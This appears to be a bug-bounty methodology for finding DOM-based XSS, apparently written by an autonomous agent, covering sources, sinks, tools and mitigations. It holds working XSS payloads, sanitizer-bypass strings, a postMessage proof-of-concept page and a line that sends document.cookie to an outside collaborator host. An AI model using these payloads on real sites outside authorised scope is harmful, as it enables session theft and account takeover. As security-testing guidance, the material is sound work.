# DOM-Based XSS Testing Methodology

**Category:** Web Application
**Sub-Category (if any):** Client-Side Injection
**Created on:** 2026-07-06
**Author:** Autonomous Bug-Bounty Agent

---

## 1. Scope & Prerequisites
- Target must be in-scope according to the program's scope file.
- Required permissions: Stored/Reflected XSS is explicitly in scope; DOM-only bugs are accepted.
- Legal note: [Reference to internal rule]^[Rule-7.3]

## 2. Overview
DOM-based XSS occurs when untrusted source data reaches a dangerous sink entirely on the client side, without server involvement. Unlike reflected/stored XSS, the payload never leaves the browser. Common sources include `document.URL`, `location.hash`, `location.search`, `window.name`, `postMessage` events, `document.referrer`, `cookies`, and `localStorage`. Dangerous sinks include `innerHTML`, `outerHTML`, `document.write`, `eval`, `setTimeout` with string argument, `setAttribute(name, userControlled)`, `script.src`, `on*` attribute setters, and jQuery methods like `$()`, `.html()`, `.append()`. Impact ranges from session hijacking to keylogging and full account takeover. Automated scanners frequently miss DOM-based vectors because they do not execute JavaScript, making manual testing essential.

## 3. Required Tools & Versions
| Tool | Minimum Version | Install Command | Official Source |
|------|----------------|----------------|-----------------|
| Burp Suite Professional | v2024.1 | N/A (commercial) | [Link][^burp-source] |
| DOM Invader (Burp extension) | Built-in Burp v2023.10+ | Included with Burp | [Link][^dom-invader-source] |
| Chromium / Google Chrome | Latest stable | system package manager | [Link][^chrome-source] |
| Nuclei | v3.3.0 | `go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest` | [Link][^nuclei-source] |
| mitmproxy | v10.0.0 | `pip install mitmproxy` | [Link][^mitmproxy-source] |

## 4. Step-by-Step Procedure

### Phase 1 — Source Identification
1. Load the target application in Chrome with DevTools open.
2. In the Console, enumerate all URL-source accessible data:
   ```javascript
   console.table({
     documentURL: document.URL,
     locationHash: location.hash,
     locationSearch: location.search,
     locationPathname: location.pathname,
     documentReferrer: document.referrer,
     windowName: window.name
   });
   ```
3. Search the JavaScript bundle for common source read patterns:
   - `document.URL`, `document.documentURI`
   - `location.hash`, `location.search`, `location.href`
   - `window.name`
   - `postMessage` listeners: `addEventListener('message', function(e) { ... })`
   - `window.location` assignments that incorporate user input
4. Use **DOM Invader** within Burp:
   - Enable **DOM Invader** from Burp's extensions tab.
   - Navigate to the target page.
   - Open Burp's browser; DOM Invader will automatically scan for message listeners and taint sources.
   - Review the **DOM Invader** tab for identified source-to-sink flows.

### Phase 2 — Sink Analysis
5. For each identified source, trace its flow into known sinks. Common dangerous sinks:
   ```javascript
   element.innerHTML = source;               // HTML injection
   element.outerHTML = source;               // HTML injection
   document.write(source);                   // HTML injection
   eval(source);                             // Code execution
   setTimeout(source, 0);                    // Code execution (string form)
   setInterval(source, 0);                   // Code execution (string form)
   new Function(source);                     // Code execution
   element.setAttribute(name, source);       // Attribute injection (e.g., href, onload)
   element.src = source;                     // Script injection
   element.onload = source;                  // Event handler injection
   jQuery.html(source);                      // HTML injection
   $(source);                                // If source starts with '<'
   ```
6. For `postMessage` listeners specifically:
   ```javascript
   // In DevTools Console, override to log all messages
   window.__originalAddEventListener = window.addEventListener;
   window.addEventListener = function(type, listener) {
     if (type === 'message') {
       console.log('[postMessage Listener Registered]', listener.toString());
     }
     return window.__originalAddEventListener(type, listener);
   };
   // Then trigger messages from console:
   window.postMessage('test', '*');
   window.postMessage(JSON.stringify({key: 'test'}), '*');
   ```
7. Use DOM Invader's **"Scan a postMessage listener"** feature:
   - Right-click → "Invade DOM" → "Scan this message handler".
   - DOM Invader automatically crafts taint payloads and monitors sinks.

### Phase 3 — Taint Flow Analysis (Manual)
8. Set breakpoints in Sources tab on suspected sink lines.
9. Re-trigger the flow with a unique taint marker (e.g., `TAINT-1234` in the URL hash).
10. Step through the call stack in DevTools:
    - Observe how the value is transformed (URL-decoded, substring'd, etc.).
    - Check if any sanitization is applied (DOMPurify? escapeHTML? regex strip?).
11. Common bypasses for weak sanitizers:
    ```javascript
    // Bypassing tag-stripping regex
    location.hash = "#<img src=x onerror=alert(1)>";
    // If only <script> is stripped:
    location.hash = "#<scr<script>ipt>alert(1)</scr</script>ipt>";
    // Unicode/numeric character references:
    location.hash = "#&#x3C;img src=x onerror=alert(1)&#x3E;";
    ```

### Phase 4 — Exploit Crafting
12. Construct a minimum viable payload that triggers the sink:
    ```html
    #"><img src=x onerror=alert(document.domain)>
    #<svg onload=alert(1)>
    #javascript:alert(1)   (for setAttribute('href', source))
    ```
13. For `postMessage` exploits, create a separate PoC HTML page:
    ```html
    <html>
    <body>
      <script>
        // PoC: DOM XSS via postMessage
        var targetWin = window.open('https://target.com/vulnerable-page');
        setTimeout(function() {
          targetWin.postMessage('{"key":"<img src=x onerror=alert(1)>"}', '*');
        }, 3000);
      </script>
    </body>
    </html>
    ```

> **Tip:** Always test in a clean browser profile without extensions that might interfere. DOM Invader will auto-generate PoC HTML for postMessage vulnerabilities — save the generated file and verify it works in a fresh browser.

## 5. Verification & Validation
- Confirm `alert(document.domain)` fires — not `alert(1)` — to prove the XSS executes in the origin context, not in an iframe sandbox.
- Capture a screenshot with the browser console showing the alert origin and the URL bar (proving DOM-based, no request was sent).
- For blind DOM XSS, set up a collaborator callback:
  ```javascript
  new Image().src='https://collaborator.oastify.com/'+document.cookie
  ```
- If DOM Invader reports a confirmed flow, export the proof via Burp's "Report" feature.

## 6. Impact Assessment
- **CWE:** CWE-79 (Improper Neutralization of Input During Web Page Generation — DOM-based XSS)
- **CVSS v3.1:** 6.1 (AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N) — Reflected DOM XSS; 8.6 (AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N) — Stored DOM XSS with privileged sink
- **Real-world consequences:** Session theft, credential exfiltration, CSRF token theft, internal network scanning via JS, keylogging, phishing overlay injection.

## 7. Mitigation & Defense Recommendations
- **Short-term:** Apply CSP with `script-src 'nonce-{random}'` or strict `script-src` that blocks inline scripts. Use `trusted-types` CSP directive to enforce sanitization at sinks.
- **Long-term:** Never write user input into `innerHTML`, `document.write`, or `eval`. Use safe DOM APIs: `textContent`, `setAttribute` with allowlisted values, `createTextNode`. Sanitize with DOMPurify before inserting HTML. Validate `postMessage` origin and sanitize `event.data` before use.

## 8. Rule Mapping
| Internal Rule ID | Description |
|------------------|-------------|
| Rule-7.3 | KILL WEAK FINDINGS — Do not report XSS that requires improbable user interaction (e.g., Chrome DevTools console paste). |
| Rule-11.2 | Never submit self-XSS alone — A payload that only the victim can inject into their own browser is not a valid finding unless chained. |

## 9. References
[^1]: PortSwigger — DOM-based XSS. https://portswigger.net/web-security/dom-based (accessed 2026-07-06).
[^2]: PortSwigger — DOM Invader. https://portswigger.net/burp/documentation/desktop/tools/dom-invader (accessed 2026-07-06).
[^3]: OWASP — DOM-based XSS Prevention Cheat Sheet. https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html (accessed 2026-07-06).
[^burp-source]: https://portswigger.net/burp (accessed 2026-07-06).
[^dom-invader-source]: https://portswigger.net/burp/documentation/desktop/tools/dom-invader (accessed 2026-07-06).
[^chrome-source]: https://www.google.com/chrome/ (accessed 2026-07-06).
[^nuclei-source]: https://github.com/projectdiscovery/nuclei (accessed 2026-07-06).
[^mitmproxy-source]: https://mitmproxy.org/ (accessed 2026-07-06).
[^Rule-7.3]: KILL WEAK FINDINGS — Internal policy on rejecting low-effort or theoretical vulnerabilities.
[^Rule-11.2]: Self-XSS submissions without a chained attack vector are not eligible for bounty.
